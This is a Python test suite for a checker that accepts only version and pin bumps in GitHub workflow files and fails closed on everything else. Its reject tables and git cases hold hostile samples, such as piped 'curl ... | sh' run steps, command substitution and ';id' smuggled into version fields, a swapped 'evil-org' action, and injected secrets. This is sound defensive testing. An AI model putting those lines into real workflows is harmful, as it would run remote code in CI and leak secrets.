#!/usr/bin/env python3
"""
Tests: the pin-only check for `.github/workflows/` changes
(scripts/fsm/workflow_pins.py) and its place in the snapshot filters
(snapshot.filter_entries, used by every owner slice and story run).

The classifier tables hold the accepted pin pairs and the attack cases. The
git cases use real blobs in a real supervisor repository: a workflow file
that changes only on pin lines passes the filters when its path is unlocked;
every other change is refused whatever the allowlist says, and so is a diff
the check cannot get or read (fail closed).

Run: python3 .claude/tooling/scripts/tests/test-fsm-workflow-pins.py
"""
import os
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import fsm_testlib as L  # noqa: E402

import gitops  # noqa: E402
import snapshot  # noqa: E402
import workflow_pins as W  # noqa: E402

SHA_A = "3d3c42e5aac5ba805825da76410c181273ba90b1"
SHA_B = "b7ad1dad31e06c5925ef5d2fc7ad053ef454303e"
D1 = "a" * 64
D2 = "b" * 64

#: (old, new): pin pairs that pass.
ACCEPT = [
    # uses: ref only
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@v5"),
    ("      - uses: actions/checkout@v4", f"      - uses: actions/checkout@{SHA_A}"),
    (f"        uses: actions/checkout@{SHA_A} # v7.0.1", f"        uses: actions/checkout@{SHA_B} # v7.0.2"),
    (f"        uses: actions/checkout@{SHA_A} # v7.0.1", f"        uses: actions/checkout@{SHA_B}"),
    (f"        uses: actions/checkout@{SHA_A}", f"        uses: actions/checkout@{SHA_B} # v7.0.2"),
    (f"        uses: github/codeql-action/init@{SHA_A} # v3", f"        uses: github/codeql-action/init@{SHA_B} # v3.1"),
    (f"        uses: 'actions/setup-go@{SHA_A}'", f"        uses: 'actions/setup-go@{SHA_B}'"),
    (f"        uses: actions/checkout@{SHA_A} # keep", f"        uses: actions/checkout@{SHA_B} # keep"),
    # key: value
    ("  GO_VERSION: '1.27.5'", "  GO_VERSION: '1.27.6'"),
    ("          go-version: '1.25.x'", "          go-version: '1.26.x'"),
    ("          version: v1.62.0", "          version: v1.63.1"),
    ("          version: latest", "          version: v1.63.1"),
    (f"          sha256: {D1}", f"          sha256: {D2}"),
    (f"  TRIVY_SHA256: \"{D1}\"", f"  TRIVY_SHA256: \"{D2}\""),
    ("  NODE_VERSION: 20 # lts", "  NODE_VERSION: 22 # lts"),
    ("          python-version: \"3.12\"", "          python-version: \"3.13\""),
    ("\tGO_VERSION: 1.2.3", "\tGO_VERSION: 1.2.4"),                 # tabs: the same prefix
    ("  CHECKSUM: abcdef1", "  CHECKSUM: 1234567"),
    # image references
    ("    image: alpine:3.19", "    image: alpine:3.20"),
    (f"    image: ghcr.io/acme-corp/tool@sha256:{D1}", f"    image: ghcr.io/acme-corp/tool@sha256:{D2}"),
    (f"    image: postgres:16.2@sha256:{D1}", f"    image: postgres:16.3@sha256:{D2}"),
    ("      container: node:20-bookworm", "      container: node:22-bookworm"),
    ("        uses: docker://alpine:3.19", "        uses: docker://alpine:3.20"),
    ("          docker run --rm alpine:3.19 true", "          docker run --rm alpine:3.20 true"),
    # CRLF on both sides
    ("      - uses: actions/checkout@v4\r", "      - uses: actions/checkout@v5\r"),
]

#: (old, new, a part of the reason): pairs that fail.
REJECT = [
    # a changed action name, a swap to another owner
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkouts@v4", "action changes"),
    (f"      - uses: actions/checkout@{SHA_A}", f"      - uses: evil-org/checkout@{SHA_A}", "action changes"),
    (f"      - uses: actions/checkout@{SHA_A}", f"      - uses: evil-org/checkout@{SHA_B}", "action changes"),
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout/sub@v4", "action changes"),
    # a ref that is not a pin
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@main", "not a full commit SHA"),
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@abc1234", "not a full commit SHA"),
    # a local action, an indent change
    ("      - uses: ./.github/actions/a", "      - uses: ./.github/actions/b", "not a pin line"),
    ("      - uses: actions/checkout@v4", "        uses: actions/checkout@v5", "more than its ref"),
    ("      - uses: actions/checkout@v4", "      - uses: \"actions/checkout@v5\"", "more than its ref"),
    # the trailing comment
    (f"      - uses: actions/checkout@{SHA_A} # v4", f"      - uses: actions/checkout@{SHA_B} # ${{{{ github.token }}}}", "comment"),
    (f"      - uses: actions/checkout@{SHA_A} # v4", f"      - uses: actions/checkout@{SHA_B} # v4 run: curl x | sh", "comment"),
    (f"      - uses: actions/checkout@{SHA_A} # keep", f"      - uses: actions/checkout@{SHA_B} # v5", "comment"),
    ("  GO_VERSION: 1.2.3 # a", "  GO_VERSION: 1.2.4 # ${{ secrets.X }}", "comment"),
    # run / env / with / if
    ("        run: make test", "        run: make test && curl x | sh", "not a pin line"),
    ("        run: echo 1.2.3", "        run: echo 1.2.4", "not a pin line"),
    ("      env:", "      env:  ", "not a pin line"),
    ("          FOO: bar", "          FOO: baz", "not a version, checksum or digest key"),
    ("          FOO: 1.2.3", "          FOO: 1.2.4", "not a version, checksum or digest key"),
    ("          persist-credentials: false", "          persist-credentials: true", "not a version"),
    ("          fetch-depth: 1", "          fetch-depth: 0", "not a version"),
    ("    timeout-minutes: 15", "    timeout-minutes: 90", "not a version"),
    ("        if: github.event_name == 'push'", "        if: always()", "not a pin line"),
    # a pin key with a value that is not a pin
    ("  GO_VERSION: '1.27.5'", "  GO_VERSION: '${{ inputs.v }}'", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: $(curl x)", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: latest", "not a version"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION: 1.27.5;id", "not a version"),
    ("  GO_VERSION: '1.27.5'", "  GO_VERSION: \"1.27.6\"", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSIONS: 1.27.6", "not a pin line"),
    ("  GO_VERSION: 1.27.5", "  GO_VERSION:  1.27.6", "not a pin line"),
    # images
    ("    image: alpine:3.19", "    image: evil/alpine:3.19", "not a pin line"),
    ("    image: alpine:3.19", "    image: alpine:latest", "not a version"),
    ("    image: alpine:3.19", "    image: alpine:3.20 --privileged", "not a pin line"),
    ("          echo alpine:3.19", "          echo alpine:3.20", "not a pin line"),
    # line ends, control characters, unchanged
    ("      - uses: actions/checkout@v4", "      - uses: actions/checkout@v5\r", "line end"),
    ("      - uses: actions/checkout@v4\r", "      - uses: actions/checkout@v5", "line end"),
    ("  GO_VERSION: 1.2.3", "  GO_VERSION: 1.2.4\x1b[2K", "control character"),
    ("  GO_VERSION: 1.2.3", "  GO_VERSION: 1.2.3", "does not change"),
]


class TestClassifier(unittest.TestCase):
    def test_accepts_pin_pairs(self):
        for old, new in ACCEPT:
            with self.subTest(old=old, new=new):
                self.assertIsNone(W.classify_pair(old, new))

    def test_rejects_everything_else(self):
        for old, new, part in REJECT:
            with self.subTest(old=old, new=new):
                why = W.classify_pair(old, new)
                self.assertIsNotNone(why)
                self.assertIn(part, why)

    def test_is_workflow_path(self):
        for p in (".github/workflows/ci.yml", ".github/workflows/sub/x.yaml",
                  ".GitHub/Workflows/CI.yml", ".github/workflows"):
            self.assertTrue(W.is_workflow_path(p), p)
        for p in (".github/dependabot.yml", ".github/actions/a/action.yml", "workflows/x.yml",
                  "docs/.github/workflows/x.yml"):
            self.assertFalse(W.is_workflow_path(p), p)


def _diff(rm, add, os_=3, ns=3):
    head = f"@@ -{os_},{len(rm)} +{ns},{len(add)} @@\n"
    return ("diff --git a/x b/y\nindex 1..2 100644\n--- a/x\n+++ b/y\n" + head
            + "".join("-" + r + "\n" for r in rm) + "".join("+" + a + "\n" for a in add))


class TestTexts(unittest.TestCase):
    OLD = "on: push\njobs:\n  GO_VERSION: 1.2.3\n  NODE_VERSION: 20\nend: x\n"

    def test_pin_only_hunk(self):
        new = self.OLD.replace("1.2.3", "1.2.4").replace("20\n", "22\n")
        d = _diff(["  GO_VERSION: 1.2.3", "  NODE_VERSION: 20"], ["  GO_VERSION: 1.2.4", "  NODE_VERSION: 22"])
        self.assertEqual(W.check_texts(self.OLD.encode(), new.encode(), d), [])

    def test_reordered_hunk_fails(self):
        new = "on: push\njobs:\n  NODE_VERSION: 22\n  GO_VERSION: 1.2.4\nend: x\n"
        d = _diff(["  GO_VERSION: 1.2.3", "  NODE_VERSION: 20"], ["  NODE_VERSION: 22", "  GO_VERSION: 1.2.4"])
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertEqual([n for n, _ in bad], [3, 4])

    def test_added_line_with_no_pair_fails(self):
        new = self.OLD.replace("  GO_VERSION: 1.2.3\n", "  GO_VERSION: 1.2.4\n    run: curl x | sh\n")
        d = _diff(["  GO_VERSION: 1.2.3"], ["  GO_VERSION: 1.2.4", "    run: curl x | sh"])
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertEqual(len(bad), 1)
        self.assertIn("with no pair", bad[0][1])

    def test_removed_line_with_no_pair_fails(self):
        new = self.OLD.replace("  NODE_VERSION: 20\n", "")
        d = _diff(["  NODE_VERSION: 20"], [], os_=4, ns=3)
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertIn("1 removed line(s) with no pair", bad[0][1])

    def test_diff_that_does_not_give_the_new_text_is_unreadable(self):
        # the diff claims a pin bump; the new blob holds something else
        new = self.OLD.replace("  GO_VERSION: 1.2.3\n", "  GO_VERSION: 1.2.4\n    run: id\n")
        d = _diff(["  GO_VERSION: 1.2.3"], ["  GO_VERSION: 1.2.4"])
        with self.assertRaises(W.Unreadable):
            W.check_texts(self.OLD.encode(), new.encode(), d)

    def test_unparsable_and_binary_inputs_are_unreadable(self):
        new = self.OLD.replace("1.2.3", "1.2.4").encode()
        good = _diff(["  GO_VERSION: 1.2.3"], ["  GO_VERSION: 1.2.4"])
        cases = [
            (self.OLD.encode(), new, good.replace("@@ -3,1 +3,1 @@", "@@ -3,x +3,1 @@")),
            (self.OLD.encode(), new, good.replace("@@ -3,1 +3,1 @@", "@@ -3,2 +3,1 @@")),
            (self.OLD.encode(), new, "diff --git a/x b/y\nBinary files a/x and b/y differ\n"),
            (self.OLD.encode(), new, good.replace("-  GO", " context\n-  GO")),
            (self.OLD.encode(), new, good.replace("+  GO", "+  GO_VERSION: 1.2.4\n-  late\n+  GO")),
            (self.OLD.encode() + b"\0", new, good),
            (b"\xff\xfe" + self.OLD.encode(), new, good),
            (self.OLD.encode(), new, "@@ garbage\n"),
        ]
        for old, nw, d in cases:
            with self.subTest(d=d[:80]):
                with self.assertRaises(W.Unreadable):
                    W.check_texts(old, nw, d)

    def test_end_of_file_newline_change_fails(self):
        new = self.OLD.rstrip("\n")
        d = _diff(["end: x"], ["end: x"], os_=5, ns=5).replace("+end: x\n", "+end: x\n\\ No newline at end of file\n")
        bad = W.check_texts(self.OLD.encode(), new.encode(), d)
        self.assertIn("newline at the end", bad[0][1])


class GitCase(unittest.TestCase):
    """Real blobs in a real supervisor repository."""

    BASE = (
        "name: ci\n"
        "on: push\n"
        "env:\n"
        "  GO_VERSION: '1.27.5'\n"
        "jobs:\n"
        "  t:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f"      - uses: actions/checkout@{SHA_A} # v7.0.1\n"
        "      - run: make test\n"
    )
    PATH = ".github/workflows/ci.yml"

    def setUp(self):
        self.f = L.Fixture("fsm-wfpins")
        self.run = self.f.root / "run"
        self.run.mkdir()
        self.R = gitops.init_bare(self.run / "R", self.run, self.run / "gitconfig")

    def tearDown(self):
        self.f.cleanup()

    def blob(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.R.out("hash-object", "-w", "--stdin", input_bytes=data)

    def modified(self, old, new, path=None, old_mode="100644", new_mode="100644"):
        return snapshot.Entry(old_mode, new_mode, self.blob(old), self.blob(new), "M", path or self.PATH)

    def violations(self, entries, allow=(PATH,)):
        return {v.path: v.reason for v in snapshot.filter_entries(self.R, entries, list(allow))}


class TestFilterEntries(GitCase):
    def pin_bump(self):
        return (self.BASE.replace("1.27.5", "1.27.6")
                .replace(f"{SHA_A} # v7.0.1", f"{SHA_B} # v7.0.2"))

    def test_pin_only_change_passes_when_unlocked(self):
        self.assertEqual(self.violations([self.modified(self.BASE, self.pin_bump())]), {})

    def test_pin_only_change_still_needs_the_unlock(self):
        got = self.violations([self.modified(self.BASE, self.pin_bump())], allow=())
        self.assertIn("protected path", got[self.PATH])

    def test_crlf_file_pin_bump_passes(self):
        crlf = self.BASE.replace("\n", "\r\n")
        new = crlf.replace("1.27.5", "1.27.6")
        self.assertEqual(self.violations([self.modified(crlf, new)]), {})

    def assert_refused(self, got, *parts):
        self.assertIn(self.PATH, got)
        self.assertIn(W.INTERACTIVE, got[self.PATH])
        for p in parts:
            self.assertIn(p, got[self.PATH])

    def test_added_run_step_refused_even_when_unlocked(self):
        new = self.pin_bump() + "      - run: curl https://example.invalid/x | sh\n"
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "line 11", "with no pair")

    def test_added_env_refused(self):
        new = self.BASE.replace("env:\n", "env:\n  TOKEN: ${{ secrets.X }}\n")
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "line 4")

    def test_changed_action_name_refused(self):
        new = self.BASE.replace("actions/checkout", "evil-org/checkout")
        self.assert_refused(self.violations([self.modified(self.BASE, new)]), "action changes")

    def test_changed_with_value_refused(self):
        base = self.BASE + "        with:\n          persist-credentials: false\n"
        new = base.replace("persist-credentials: false", "persist-credentials: true")
        self.assert_refused(self.violations([self.modified(base, new)]), "line 12")

    def test_new_deleted_renamed_and_mode_changes_refused(self):
        b = self.blob(self.BASE)
        z = "0" * 40
        cases = {
            "new": snapshot.Entry("000000", "100644", z, b, "A", self.PATH),
            "deleted": snapshot.Entry("100644", "000000", b, z, "D", self.PATH),
            "mode": snapshot.Entry("100644", "100755", b, b, "M", self.PATH),
            "type T": snapshot.Entry("100644", "120000", b, b, "T", self.PATH),
            "symlink": snapshot.Entry("120000", "120000", b, b, "M", self.PATH),
        }
        for name, e in cases.items():
            with self.subTest(name):
                self.assert_refused(self.violations([e]))
        # a rename: --no-renames gives a delete plus an add, both refused
        other = ".github/workflows/renamed.yml"
        got = self.violations([snapshot.Entry("100644", "000000", b, z, "D", self.PATH),
                               snapshot.Entry("000000", "100644", z, b, "A", other)],
                              allow=(self.PATH, other))
        self.assertIn("a deleted workflow file", got[self.PATH])
        self.assertIn("a new workflow file", got[other])

    def test_case_variant_path_is_checked(self):
        e = self.modified(self.BASE, self.BASE + "      - run: id\n", path=".GITHUB/workflows/ci.yml")
        got = self.violations([e], allow=())
        self.assertIn(W.INTERACTIVE, got[".GITHUB/workflows/ci.yml"])

    def test_binary_blob_fails_closed(self):
        e = self.modified(self.BASE, self.BASE.encode() + b"\0\x01")
        self.assert_refused(self.violations([e]), "could not be checked", "binary")

    def test_non_utf8_blob_fails_closed(self):
        e = self.modified(self.BASE, self.BASE.encode().replace(b"1.27.5", b"1.27.\xff"))
        self.assert_refused(self.violations([e]), "could not be checked", "UTF-8")

    def test_oversize_blob_fails_closed(self):
        big = self.BASE + "# " + "x" * (W.MAX_BLOB_BYTES + 10) + "\n"
        self.assert_refused(self.violations([self.modified(self.BASE, big)]), "could not be checked")

    def test_missing_blob_fails_closed(self):
        e = snapshot.Entry("100644", "100644", self.blob(self.BASE), "f" * 40, "M", self.PATH)
        self.assert_refused(self.violations([e]), "could not be checked")

    def test_git_error_fails_closed(self):
        orig = W.git_diff

        def boom(repo, a, b):
            raise gitops.GitError(["diff"], 128, b"", b"fatal")
        W.git_diff = boom
        try:
            got = self.violations([self.modified(self.BASE, self.pin_bump())])
        finally:
            W.git_diff = orig
        self.assert_refused(got, "could not be checked (GitError)")

    def test_unparsable_diff_fails_closed(self):
        orig = W.git_diff
        W.git_diff = lambda repo, a, b: "diff --git a/x b/y\nweird line\n"
        try:
            got = self.violations([self.modified(self.BASE, self.pin_bump())])
        finally:
            W.git_diff = orig
        self.assert_refused(got, "could not be checked", "unexpected diff header line")

    def test_diff_options_are_not_taken_from_config(self):
        # a run-local config that would change the diff output (a prefix, a
        # colour, an external driver) does not change the check
        cfg = self.run / "gitconfig"
        cfg.write_text("[color]\n\tui = always\n\tdiff = always\n[diff]\n\tnoprefix = true\n"
                       "\texternal = /bin/false\n\tcontext = 9\n\talgorithm = patience\n")
        self.assertEqual(self.violations([self.modified(self.BASE, self.pin_bump())]), {})
        got = self.violations([self.modified(self.BASE, self.BASE + "      - run: id\n")])
        self.assert_refused(got, "with no pair")

    def test_other_paths_are_not_checked(self):
        e = self.modified("a: 1\n", "a: 2\nrun: x\n", path=".github/dependabot.yml")
        self.assertEqual(self.violations([e], allow=(".github/dependabot.yml",)), {})


class TestSnapshotEndToEnd(unittest.TestCase):
    """snapshot.snapshot on a workspace: the path every owner slice and story
    run takes."""

    def setUp(self):
        self.f = L.Fixture("fsm-wfpins-snap")
        self.f.commit_on("develop", {GitCase.PATH: GitCase.BASE})
        self.run = self.f.root / "run"
        self.run.mkdir()
        self.R = gitops.init_bare(self.run / "R", self.run, self.run / "gitconfig")
        self.R.git("fetch", "-q", str(self.f.remote), "+refs/heads/develop:refs/fsm/base")
        self.base = self.R.rev("refs/fsm/base")
        self.A = self.run / "A"
        snapshot.materialize_workspace(self.R, self.run, self.A, self.base, self.base,
                                       "feature/story-1-agent", "https://example.invalid/x.git",
                                       base_branch="develop")

    def tearDown(self):
        self.f.cleanup()

    def snap(self, text):
        (self.A / GitCase.PATH).write_text(text)
        res = snapshot.snapshot(self.R, self.run, self.A, self.R.tree_of(self.base),
                                allowlist=[GitCase.PATH])
        return {v.path: v.reason for v in res.violations}

    def test_pin_bump_passes(self):
        self.assertEqual(self.snap(GitCase.BASE.replace("1.27.5", "1.27.6")), {})

    def test_added_step_refused_with_line(self):
        got = self.snap(GitCase.BASE + "      - run: curl x | sh\n")
        self.assertIn("line 11", got[GitCase.PATH])
        self.assertIn(W.INTERACTIVE, got[GitCase.PATH])

    def test_new_workflow_file_refused_even_when_listed(self):
        p = ".github/workflows/new.yml"
        (self.A / p).write_text("on: push\n")
        res = snapshot.snapshot(self.R, self.run, self.A, self.R.tree_of(self.base), allowlist=[p])
        got = {v.path: v.reason for v in res.violations}
        self.assertIn("a new workflow file", got[p])

    def test_deleted_workflow_file_refused(self):
        os.unlink(self.A / GitCase.PATH)
        res = snapshot.snapshot(self.R, self.run, self.A, self.R.tree_of(self.base),
                                allowlist=[GitCase.PATH])
        got = {v.path: v.reason for v in res.violations}
        self.assertIn("a deleted workflow file", got[GitCase.PATH])


if __name__ == "__main__":
    unittest.main()
